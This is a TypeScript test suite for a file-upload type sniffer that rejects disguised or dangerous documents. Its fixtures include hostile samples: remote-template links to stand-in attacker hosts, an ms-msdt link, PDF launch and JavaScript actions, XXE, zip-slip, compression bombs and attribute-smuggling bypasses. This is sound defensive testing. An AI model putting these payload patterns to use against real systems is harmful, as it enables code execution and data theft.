import { mkdtemp, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { deflateRawSync } from "node:zlib";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { sniff, sniffFile, type ByteSource } from "../files/sniff";

function source(bytes: Uint8Array): ByteSource {
  return {
    size: bytes.length,
    read: async (offset, length) => bytes.subarray(offset, offset + length),
  };
}

interface ZipSpec {
  name: string;
  content?: string;
  deflate?: boolean;
  compSizeOverride?: number;
  uncompSizeOverride?: number;
  lhFlags?: number;
  lhMethodOverride?: number;
  lhNameOverride?: string;
  extra?: Buffer;
}

function makeZip(
  specs: Array<string | ZipSpec>,
  opts: {
    zip64?: boolean;
    zip64Locator?: boolean;
    badSignature?: boolean;
    trailingEocdBytes?: Buffer;
    trailingCdBytes?: Buffer;
    declaredEntriesOverride?: number;
    multiDisk?: boolean;
  } = {},
): Buffer {
  const localParts: Buffer[] = [];
  const cdParts: Buffer[] = [];
  let offset = 0;

  for (const item of specs) {
    const spec: ZipSpec = typeof item === "string" ? { name: item } : item;
    const rawContent = Buffer.from(
      spec.content ??
        (spec.name === "[Content_Types].xml"
          ? '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>'
          : spec.name.endsWith(".rels")
            ? '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"></Relationships>'
            : "<xml/>"),
      "utf8",
    );
    const useDeflate = spec.deflate ?? false;
    const compressed = useDeflate ? deflateRawSync(rawContent) : rawContent;
    const nameBytes = Buffer.from(spec.name, "utf8");
    const lhNameBytes = Buffer.from(spec.lhNameOverride ?? spec.name, "utf8");

    const lh = Buffer.alloc(30 + lhNameBytes.length);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(spec.lhFlags ?? 0, 6);
    lh.writeUInt16LE(spec.lhMethodOverride ?? (useDeflate ? 8 : 0), 8);
    lh.writeUInt32LE(compressed.length, 18);
    lh.writeUInt32LE(rawContent.length, 22);
    lh.writeUInt16LE(lhNameBytes.length, 26);
    lhNameBytes.copy(lh, 30);

    const localOffset = offset;
    localParts.push(lh, compressed);
    offset += lh.length + compressed.length;

    const extra = spec.extra ?? Buffer.alloc(0);
    const cd = Buffer.alloc(46 + nameBytes.length + extra.length);
    cd.writeUInt32LE(opts.badSignature ? 0x12345678 : 0x02014b50, 0);
    cd.writeUInt16LE(useDeflate ? 8 : 0, 10);
    cd.writeUInt32LE(spec.compSizeOverride ?? compressed.length, 20);
    cd.writeUInt32LE(spec.uncompSizeOverride ?? rawContent.length, 24);
    cd.writeUInt16LE(nameBytes.length, 28);
    cd.writeUInt16LE(extra.length, 30);
    cd.writeUInt32LE(localOffset, 42);
    nameBytes.copy(cd, 46);
    if (extra.length > 0) extra.copy(cd, 46 + nameBytes.length);
    cdParts.push(cd);
  }

  if (opts.trailingCdBytes) cdParts.push(opts.trailingCdBytes);
  const cdBuf = Buffer.concat(cdParts);

  const locator = opts.zip64Locator ? Buffer.alloc(20) : Buffer.alloc(0);
  if (opts.zip64Locator) locator.writeUInt32LE(0x07064b50, 0);

  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  if (opts.multiDisk) eocd.writeUInt16LE(1, 4);
  const count = opts.declaredEntriesOverride ?? specs.length;
  eocd.writeUInt16LE(count, 8);
  eocd.writeUInt16LE(count, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(opts.zip64 ? 0xffffffff : offset, 16);

  return Buffer.concat([
    ...localParts,
    cdBuf,
    locator,
    eocd,
    opts.trailingEocdBytes ?? Buffer.alloc(0),
  ]);
}

function makePng(width: number, height: number): Buffer {
  const b = Buffer.alloc(29);
  Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]).copy(b, 0);
  b.writeUInt32BE(13, 8);
  b.write("IHDR", 12, "ascii");
  b.writeUInt32BE(width, 16);
  b.writeUInt32BE(height, 20);
  return b;
}

function makeJpeg(width: number, height: number): Buffer {
  return Buffer.from([
    0xff,
    0xd8,
    0xff,
    0xe0,
    0x00,
    0x10,
    0x4a,
    0x46,
    0x49,
    0x46,
    0x00,
    0x01,
    0x01,
    0x00,
    0x00,
    0x01,
    0x00,
    0x01,
    0x00,
    0x00,
    0xff,
    0xc0,
    0x00,
    0x0b,
    0x08,
    (height >> 8) & 0xff,
    height & 0xff,
    (width >> 8) & 0xff,
    width & 0xff,
    0x01,
    0x01,
    0x11,
    0x00,
    0xff,
    0xd9,
  ]);
}

function makeWebpVp8L(width: number, height: number): Buffer {
  const b = Buffer.alloc(34);
  b.write("RIFF", 0, "ascii");
  b.writeUInt32LE(26, 4);
  b.write("WEBP", 8, "ascii");
  b.write("VP8L", 12, "ascii");
  b.writeUInt32LE(14, 16);
  b[20] = 0x2f;
  const bits = ((width - 1) & 0x3fff) | (((height - 1) & 0x3fff) << 14);
  b.writeUInt32LE(bits >>> 0, 21);
  return b;
}

function makeCfb(entries: Array<{ name: string; type: number }>, rootClsid?: number[]): Buffer {
  const header = Buffer.alloc(512, 0xff);
  Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]).copy(header, 0);
  header.writeUInt16LE(3, 26); // v3
  header.writeUInt16LE(9, 30); // 512-byte sectors
  header.writeUInt32LE(1, 48); // first directory sector = 1
  header.writeUInt32LE(0, 76); // first FAT sector = 0

  const fat = Buffer.alloc(512, 0xff);
  fat.writeUInt32LE(0xfffffffd, 0); // FAT sector
  fat.writeUInt32LE(0xfffffffe, 4); // Dir end of chain

  const dir = Buffer.alloc(512, 0);
  entries.slice(0, 4).forEach((entry, idx) => {
    const off = idx * 128;
    const utf16 = Buffer.from(`${entry.name}\0`, "utf16le");
    utf16.copy(dir, off, 0, Math.min(utf16.length, 64));
    dir.writeUInt16LE(Math.min(utf16.length, 64), off + 64);
    dir[off + 66] = entry.type;
    if (idx === 0 && rootClsid) {
      Buffer.from(rootClsid).copy(dir, off + 80);
    }
  });

  return Buffer.concat([header, fat, dir]);
}

function pdfWithStream(data: string, after: string): Uint8Array {
  return new TextEncoder().encode(
    [
      "%PDF-1.7",
      "1 0 obj",
      "<</Length 1>>",
      "stream",
      data,
      "endstream",
      "endobj",
      after,
      "%%EOF\n",
    ].join("\n"),
  );
}

/** A message past 7 MB: its folder is listed beyond the sectors the header alone can place. */
function makeLargeMsg(entry: string): Buffer {
  const DIR_SECTOR = 109 * 128;
  const at = (sector: number) => (sector + 1) * 512;
  const small = makeCfb([
    { name: "Root Entry", type: 5 },
    { name: entry, type: 2 },
    { name: "__properties_version1.0", type: 2 },
  ]);
  const b = Buffer.alloc(at(DIR_SECTOR + 1));
  small.copy(b, 0, 0, 512);
  b.writeUInt32LE(DIR_SECTOR, 48);
  b.writeUInt32LE(110, 68);
  b.writeUInt32LE(1, 72);
  for (let i = 0; i < 109; i++) b.writeUInt32LE(i, 76 + i * 4);
  b.fill(0xff, at(0), at(111));
  b.writeUInt32LE(109, at(110));
  b.writeUInt32LE(0xfffffffe, at(110) + 508);
  b.writeUInt32LE(0xfffffffe, at(109));
  small.copy(b, at(DIR_SECTOR), 1024, 1536);
  return b;
}

const DOCX = ["[Content_Types].xml", "_rels/.rels", "word/document.xml", "docProps/core.xml"];
const XLSX = ["[Content_Types].xml", "xl/workbook.xml", "xl/worksheets/sheet1.xml"];
const PPTX = ["[Content_Types].xml", "ppt/presentation.xml"];

const VALID_MSG = makeCfb([
  { name: "Root Entry", type: 5 },
  { name: "__properties_version1.0", type: 2 },
  { name: "__substg1.0_0037001F", type: 2 },
]);

const bytes = (...values: number[]) => Uint8Array.from(values);
const text = (value: string) => new TextEncoder().encode(value);

describe("sniff (ADR-0026 §4): magic bytes decide, the extension must agree", () => {
  it.each([
    ["a.pdf", text("%PDF-1.7\n%...\n%%EOF\n"), "application/pdf"],
    ["a.png", makePng(64, 32), "image/png"],
    ["a.jpg", makeJpeg(100, 100), "image/jpeg"],
    ["a.JPEG", makeJpeg(16, 16), "image/jpeg"],
    ["a.gif", text("GIF89a\x10\x00\x10\x00"), "image/gif"],
    ["a.webp", makeWebpVp8L(32, 32), "image/webp"],
    ["mail.msg", VALID_MSG, "application/vnd.ms-outlook"],
    ["notes.txt", text("Hello, été\r\nsecond line"), "text/plain; charset=utf-8"],
    ["data.csv", text("\uFEFFa,b\n1,2\n"), "text/csv; charset=utf-8"],
    ["mail.eml", text("Received: from x\r\nSubject: hi\r\n\r\nbody"), "message/rfc822"],
    ["mail.eml", text("MIME-Version: 1.0\nFrom: a@b.c\n"), "message/rfc822"],
  ])("%s is accepted as %s", async (name, content, type) => {
    expect(await sniff(source(content), name)).toEqual({ ok: true, contentType: type });
  });

  it.each([
    [".docx", DOCX, "wordprocessingml.document"],
    [".xlsx", XLSX, "spreadsheetml.sheet"],
    [".pptx", PPTX, "presentationml.presentation"],
  ])("an Office %s is recognised by its parts", async (ext, names, type) => {
    const result = await sniff(source(makeZip(names, { multiDisk: false })), `file${ext}`);
    expect(result.ok && result.contentType.endsWith(type)).toBe(true);
  });

  it("allows harmless https hyperlinks inside .rels while blocking external templates and SMB", async () => {
    const withHyperlink = makeZip([
      "[Content_Types].xml",
      {
        name: "word/_rels/document.xml.rels",
        deflate: true,
        content:
          '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com" TargetMode="External"/></Relationships>',
      },
      "word/document.xml",
    ]);
    expect((await sniff(source(withHyperlink), "links.docx")).ok).toBe(true);

    const withExternalTemplate = makeZip([
      "[Content_Types].xml",
      {
        name: "word/_rels/settings.xml.rels",
        deflate: true,
        content:
          '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="file://attacker/share/evil.dotm" TargetMode="External"/></Relationships>',
      },
      "word/document.xml",
    ]);
    expect(await sniff(source(withExternalTemplate), "template.docx")).toEqual({
      ok: false,
      reason: "type",
    });

    const withEncodedExternal = makeZip([
      "[Content_Types].xml",
      {
        name: "word/_rels/settings.xml.rels",
        content:
          '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/x.dotm" TargetMode="&#x45;xternal"/></Relationships>',
      },
      "word/document.xml",
    ]);
    expect(await sniff(source(withEncodedExternal), "encoded.docx")).toEqual({
      ok: false,
      reason: "type",
    });
  });

  it.each([
    ["a PDF named .docx", "a.docx", text("%PDF-1.4\n%%EOF")],
    ["a PDF missing %%EOF", "a.pdf", text("%PDF-1.7\nno trailer")],
    ["a PDF with /JavaScript", "a.pdf", text("%PDF-1.7\n1 0 obj<</JavaScript (alert(1))>>\n%%EOF")],
    ["a PDF with /Launch", "a.pdf", text("%PDF-1.7\n/Launch /F (cmd.exe)\n%%EOF")],
    [
      "a PDF that starts a program after its streams",
      "a.pdf",
      pdfWithStream("data", "/Launch /F (cmd.exe)"),
    ],
    ["a PNG pixel bomb (9000x9000)", "bomb.png", makePng(9000, 9000)],
    ["a PNG of few pixels but an absurd side", "bomb.png", makePng(40_000, 1)],
    ["a PNG 0-width", "zero.png", makePng(0, 10)],
    ["a JPEG pixel bomb", "bomb.jpg", makeJpeg(10_000, 9000)],
    ["a GIF pixel bomb", "bomb.gif", Buffer.from("GIF89a\x00\x20\x00\x20")],
    ["a WebP pixel bomb", "bomb.webp", makeWebpVp8L(8193, 8193)],
    ["a PNG named .jpg", "a.jpg", makePng(10, 10)],
    ["a JPEG named .pdf", "a.pdf", makeJpeg(10, 10)],
    ["a Word file named .xlsx", "a.xlsx", makeZip(DOCX)],
    ["a plain ZIP named .docx", "a.docx", makeZip(["readme.txt", "src/main.c"])],
    ["a ZIP without [Content_Types].xml", "a.docx", makeZip(["word/document.xml"])],
    ["an Office file with macros", "a.docx", makeZip([...DOCX, "word/vbaProject.bin"])],
    ["a Windows-backslash macro entry", "a.docx", makeZip([...DOCX, "word\\vbaProject.bin"])],
    [
      "a macro workbook inside a document",
      "a.docx",
      makeZip([...DOCX, "word/embeddings/Book1.xlsm"]),
    ],
    [
      "an OLE package inside a document",
      "a.docx",
      makeZip([...DOCX, "word/embeddings/oleObject1.bin"]),
    ],
    ["an ActiveX OOXML entry", "a.xlsx", makeZip([...XLSX, "xl/activeX/activeX1.xml"])],
    ["an Excel 4.0 macrosheet", "a.xlsx", makeZip([...XLSX, "xl/macrosheets/sheet1.xml"])],
    [
      "a Content_Types macroEnabled override",
      "a.docx",
      makeZip([
        {
          name: "[Content_Types].xml",
          content:
            '<Types><Override ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>',
        },
        "word/document.xml",
      ]),
    ],
    [
      "an XXE DOCTYPE inside Content_Types",
      "a.docx",
      makeZip([
        { name: "[Content_Types].xml", content: '<!DOCTYPE x [<!ENTITY a "b">]><Types/>' },
        "word/document.xml",
      ]),
    ],
    [
      "an OOXML compression bomb",
      "a.docx",
      makeZip([
        "[Content_Types].xml",
        { name: "word/document.xml", compSizeOverride: 100, uncompSizeOverride: 50 * 1024 * 1024 },
      ]),
    ],
    ["duplicate entries in OOXML", "a.docx", makeZip([...DOCX, "word/document.xml"])],
    ["zip-slip traversal in OOXML", "a.docx", makeZip([...DOCX, "word/../../evil.xml"])],
    [
      "trailing CD entries past declared count",
      "a.docx",
      makeZip(DOCX, { declaredEntriesOverride: 3 }),
    ],
    ["a Zip64 archive", "a.docx", makeZip(DOCX, { zip64: true })],
    ["a Zip64 locator", "a.docx", makeZip(DOCX, { zip64Locator: true })],
    ["a multi-disk ZIP", "a.docx", makeZip(DOCX, { multiDisk: true })],
    [
      "trailing bytes after EOCD",
      "a.docx",
      makeZip(DOCX, { trailingEocdBytes: Buffer.from("polyglot") }),
    ],
    ["a damaged central directory", "a.docx", makeZip(DOCX, { badSignature: true })],
    ["a ZIP named .zip", "a.zip", makeZip(DOCX)],
    ["an OLE file named .doc", "old.doc", VALID_MSG],
    [
      "an MSI disguised as .msg",
      "installer.msg",
      makeCfb(
        [
          { name: "Root Entry", type: 5 },
          { name: "__properties_version1.0", type: 2 },
        ],
        [
          0x84, 0x10, 0x0c, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
          0x46,
        ],
      ),
    ],
    [
      "a macro .doc disguised as .msg",
      "macro.msg",
      makeCfb([
        { name: "Root Entry", type: 5 },
        { name: "WordDocument", type: 2 },
        { name: "__properties_version1.0", type: 2 },
      ]),
    ],
    [
      "a bare CFBF without MAPI entries",
      "empty.msg",
      makeCfb([
        { name: "Root Entry", type: 5 },
        { name: "RandomStream", type: 2 },
      ]),
    ],
    ["an executable named .txt", "a.txt", text("MZ\u0090\u0000\u0003")],
    ["text with a NUL byte", "a.txt", bytes(0x61, 0x00, 0x62)],
    ["invalid UTF-8", "a.csv", bytes(0x61, 0xff, 0xfe, 0x62)],
    ["UTF-16 text", "a.txt", bytes(0xff, 0xfe, 0x61, 0x00)],
    ["an e-mail without headers", "a.eml", text("Hello there\nno headers")],
    ["HTML named .html", "a.html", text("<!doctype html><script>alert(1)</script>")],
    ["SVG named .svg", "a.svg", text("<svg onload=alert(1)>")],
    ["text without an extension", "README", text("hello")],
  ])("refuses %s", async (_label, name, content) => {
    expect(await sniff(source(content), name)).toEqual({ ok: false, reason: "type" });
  });

  it("refuses Info-ZIP 0x7075 Unicode extra field mismatches", async () => {
    const mismatchExtra = Buffer.alloc(9 + 10);
    mismatchExtra.writeUInt16LE(0x7075, 0);
    mismatchExtra.writeUInt16LE(5 + 10, 2);
    mismatchExtra[4] = 1;
    mismatchExtra.writeUInt32LE(0x12345678, 5);
    mismatchExtra.write("evil.xml\0\0", 9, "utf8");
    const badZip = makeZip([
      "[Content_Types].xml",
      { name: "word/document.xml", extra: mismatchExtra },
    ]);
    expect(await sniff(source(badZip), "a.docx")).toEqual({ ok: false, reason: "type" });
  });

  it("refuses OOXML .rels external templates disguised with XML namespace prefixes or > inside attributes", async () => {
    const namespaced = makeZip([
      "[Content_Types].xml",
      "word/document.xml",
      {
        name: "word/_rels/settings.xml.rels",
        content:
          '<r:Relationships xmlns:r="http://schemas.openxmlformats.org/package/2006/relationships">' +
          '<r:Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" ' +
          'Target="\\\\attacker\\share\\evil.dotm" TargetMode="External"/>' +
          "</r:Relationships>",
      },
    ]);
    expect(await sniff(source(namespaced), "ns.docx")).toEqual({ ok: false, reason: "type" });

    const quotedGt = makeZip([
      "[Content_Types].xml",
      "word/document.xml",
      {
        name: "word/_rels/settings.xml.rels",
        content:
          '<Relationships><Relationship Id="a>b" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" ' +
          'Target="\\\\attacker\\share\\evil.dotm" TargetMode="External"/></Relationships>',
      },
    ]);
    expect(await sniff(source(quotedGt), "gt.docx")).toEqual({ ok: false, reason: "type" });

    const spoofedType = makeZip([
      "[Content_Types].xml",
      "word/document.xml",
      {
        name: "word/_rels/document.xml.rels",
        content:
          '<Relationships><Relationship Id="rId1" Type="https://evil.example/hyperlink" ' +
          'Target="https://example.com" TargetMode="External"/></Relationships>',
      },
    ]);
    expect(await sniff(source(spoofedType), "spoof.docx")).toEqual({ ok: false, reason: "type" });

    const entityQuoteBypass = makeZip([
      "[Content_Types].xml",
      "word/document.xml",
      {
        name: "word/_rels/settings.xml.rels",
        content:
          '<Relationships><Relationship Target="\\\\attacker\\share\\evil.dotm" ' +
          'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" ' +
          'TargetMode="External" ' +
          'Id="r1&#x22; Type=&#x22;http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink&#x22; Target=&#x22;https://ok.example&#x22; z=&#x22;"/></Relationships>',
      },
    ]);
    expect(await sniff(source(entityQuoteBypass), "entity-bypass.docx")).toEqual({
      ok: false,
      reason: "type",
    });

    const duplicateAttr = makeZip([
      "[Content_Types].xml",
      "word/document.xml",
      {
        name: "word/_rels/document.xml.rels",
        content:
          '<Relationships><Relationship Id="r1" Target="https://ok.example" TargetMode="External" ' +
          'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" ' +
          'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink"/></Relationships>',
      },
    ]);
    expect(await sniff(source(duplicateAttr), "dup-attr.docx")).toEqual({
      ok: false,
      reason: "type",
    });
  });

  it("refuses Excel 4.0 macrosheet content types, CFB trailing/embedded NUL tricks, and LFH mismatches", async () => {
    const macrosheetCt = makeZip([
      {
        name: "[Content_Types].xml",
        content:
          '<Types><Override PartName="/xl/sheets/m1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>',
      },
      "xl/workbook.xml",
    ]);
    expect(await sniff(source(macrosheetCt), "macrosheet.xlsx")).toEqual({
      ok: false,
      reason: "type",
    });

    const intlMacrosheetCt = makeZip([
      {
        name: "[Content_Types].xml",
        content:
          '<Types><Override PartName="/xl/sheets/m1.xml" ContentType="application/vnd.ms-excel.intlmacrosheet+xml"/></Types>',
      },
      "xl/workbook.xml",
    ]);
    expect(await sniff(source(intlMacrosheetCt), "intl.xlsx")).toEqual({
      ok: false,
      reason: "type",
    });

    const trailingNulCfb = makeCfb([
      { name: "Root Entry", type: 5 },
      { name: "WordDocument\0\0", type: 2 },
      { name: "__properties_version1.0", type: 2 },
    ]);
    expect(await sniff(source(trailingNulCfb), "doc-nul.msg")).toEqual({
      ok: false,
      reason: "type",
    });

    const embeddedNulCfb = makeCfb([
      { name: "Root Entry", type: 5 },
      { name: "Word\0Document", type: 2 },
      { name: "__properties_version1.0", type: 2 },
    ]);
    expect(await sniff(source(embeddedNulCfb), "embedded-nul.msg")).toEqual({
      ok: false,
      reason: "type",
    });

    const lfhEncrypted = makeZip([
      { name: "[Content_Types].xml", lhFlags: 0x0001 },
      "word/document.xml",
    ]);
    expect(await sniff(source(lfhEncrypted), "enc-lfh.docx")).toEqual({
      ok: false,
      reason: "type",
    });

    const lfhMethodMismatch = makeZip([
      { name: "[Content_Types].xml", lhMethodOverride: 8 },
      "word/document.xml",
    ]);
    expect(await sniff(source(lfhMethodMismatch), "method-lfh.docx")).toEqual({
      ok: false,
      reason: "type",
    });

    const lfhNameMismatch = makeZip([
      { name: "[Content_Types].xml", lhNameOverride: "[Content_Typex].xml" },
      "word/document.xml",
    ]);
    expect(await sniff(source(lfhNameMismatch), "name-lfh.docx")).toEqual({
      ok: false,
      reason: "type",
    });
  });

  it("accepts Office files written as a stream, as Google Docs exports them", async () => {
    const streamed = makeZip([
      { name: "[Content_Types].xml", deflate: true, lhFlags: 0x0808 },
      { name: "word/_rels/document.xml.rels", deflate: true, lhFlags: 0x0808 },
      "word/document.xml",
    ]);
    expect((await sniff(source(streamed), "from-google.docx")).ok).toBe(true);
  });

  it("accepts the chart data and workbooks an Office file carries", async () => {
    const withChart = makeZip([
      ...PPTX,
      "ppt/embeddings/",
      "ppt/embeddings/Microsoft_Excel_Worksheet.xlsx",
    ]);
    expect((await sniff(source(withChart), "status.pptx")).ok).toBe(true);
  });

  it("accepts a long scrolling screenshot and a phone's full-size photo", async () => {
    expect((await sniff(source(makePng(1836, 24_000)), "page.png")).ok).toBe(true);
    expect((await sniff(source(makeJpeg(9248, 6936)), "photo.jpg")).ok).toBe(true);
  });

  it("does not read a PDF's compressed data as its instructions", async () => {
    for (const pad of [0, 64 * 1024 - 60, 64 * 1024 - 8, 130 * 1024]) {
      const pdf = pdfWithStream("x".repeat(pad) + "/JS /Launch ", "");
      expect((await sniff(source(pdf), "report.pdf")).ok).toBe(true);
    }
  });

  it("finds a PDF's script wherever it falls between two reads", async () => {
    for (let pad = 64 * 1024 - 90; pad < 64 * 1024 - 40; pad++) {
      const pdf = pdfWithStream("x".repeat(pad), "/JavaScript (alert(1))");
      expect((await sniff(source(pdf), "script.pdf")).ok).toBe(false);
    }
  });

  describe("links out of an Office file", () => {
    const OFFICE = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/";
    const withLink = (type: string, target: string) =>
      makeZip([
        ...DOCX,
        {
          name: "word/_rels/document.xml.rels",
          content:
            '<Relationships><Relationship Id="r1" Type="' +
            type +
            '" Target="' +
            target +
            '" TargetMode="External"/></Relationships>',
        },
      ]);

    it.each([
      ["a phone number", OFFICE + "hyperlink", "tel:+254700000000"],
      ["a file on a shared drive", OFFICE + "hyperlink", "file:///\\\\server\\plans\\plan.docx"],
      ["a place beside the file", OFFICE + "hyperlink", "Annex%20A.docx"],
      [
        "a strict Open XML link",
        "http://purl.oclc.org/ooxml/officeDocument/relationships/hyperlink",
        "https://example.com",
      ],
      ["another workbook", OFFICE + "externalLinkPath", "file:///C:\\Budgets\\2026.xlsx"],
      ["a workbook on a team site", OFFICE + "externalLinkPath", "https://example.com/B.xlsx"],
      [
        "a workbook that has moved",
        "http://schemas.microsoft.com/office/2006/relationships/xlExternalLinkPath/xlPathMissing",
        "Budget.xlsx",
      ],
      ["a template on this PC", OFFICE + "attachedTemplate", "file:///C:\\Users\\Ann\\Report.dotx"],
      ["a linked picture", OFFICE + "image", "https://example.com/logo.png"],
      ["an online video", OFFICE + "video", "https://example.com/embed/1"],
    ])("accepts %s", async (_label, type, target) => {
      expect((await sniff(source(withLink(type, target)), "links.docx")).ok).toBe(true);
    });

    it.each([
      ["a script", OFFICE + "hyperlink", "javascript:alert(1)"],
      ["a Windows tool", OFFICE + "hyperlink", "ms-msdt:/id PCWDiagnostic"],
      ["a search on another PC", OFFICE + "hyperlink", "search-ms:query=x"],
      ["a template on the web", OFFICE + "attachedTemplate", "https://evil.example/x.dotm"],
      ["a template on another PC", OFFICE + "attachedTemplate", "file://attacker/s/evil.dotm"],
      [
        "a template on another PC, long form",
        OFFICE + "attachedTemplate",
        "file:///\\\\attacker\\s\\evil.dotm",
      ],
      [
        "a template on another PC, mixed slashes",
        OFFICE + "attachedTemplate",
        "/\\attacker/s/evil.dotm",
      ],
      ["an object on the web", OFFICE + "oleObject", "https://evil.example/x.rtf"],
      ["a page loaded in a frame", OFFICE + "frame", "https://evil.example/x"],
      ["a picture on another PC", OFFICE + "image", "file://attacker/s/x.png"],
    ])("refuses %s", async (_label, type, target) => {
      expect(await sniff(source(withLink(type, target)), "links.docx")).toEqual({
        ok: false,
        reason: "type",
      });
    });
  });

  it("walks an Outlook message of more than 7 MB to the end", async () => {
    expect((await sniff(source(makeLargeMsg("__substg1.0_0037001F")), "big.msg")).ok).toBe(true);
    expect((await sniff(source(makeLargeMsg("WordDocument")), "big.msg")).ok).toBe(false);

    const looped = makeLargeMsg("__substg1.0_0037001F");
    looped.writeUInt32LE(110, 111 * 512 + 508);
    expect((await sniff(source(looped), "loop.msg")).ok).toBe(false);
  });

  it("refuses an empty file", async () => {
    expect(await sniff(source(new Uint8Array(0)), "a.pdf")).toEqual({ ok: false, reason: "empty" });
  });

  it("checks UTF-8 across chunk boundaries and the whole file", async () => {
    const big = Buffer.alloc(200 * 1024, "a");
    big.write("é", 64 * 1024 - 1, "utf8");
    expect((await sniff(source(big), "big.txt")).ok).toBe(true);
    big[150 * 1024] = 0;
    expect((await sniff(source(big), "big.txt")).ok).toBe(false);
  });

  it("reads the first header of a long e-mail line by line", async () => {
    const eml = text(`X-Long: ${"y".repeat(5000)}\r\nSubject: s\r\n\r\nb`);
    expect((await sniff(source(eml), "long.eml")).ok).toBe(true);
  });
});

describe("sniffFile reads the file on disk", () => {
  let dir: string;
  beforeAll(async () => {
    dir = await mkdtemp(path.join(tmpdir(), "pm-sniff-"));
  });
  afterAll(async () => {
    await rm(dir, { recursive: true, force: true });
  });

  it("sniffs a stored temp file and refuses symbolic links", async () => {
    const file = path.join(dir, "upload");
    await writeFile(file, makeZip(XLSX));
    const result = await sniffFile(file, "Budget.xlsx");
    expect(result.ok).toBe(true);

    const link = path.join(dir, "link.xlsx");
    let createdLink = false;
    try {
      await symlink(file, link);
      createdLink = true;
    } catch {
      createdLink = false;
    }
    if (createdLink) {
      await expect(sniffFile(link, "Budget.xlsx")).rejects.toThrow(/symbolic link/);
    }
  });
});
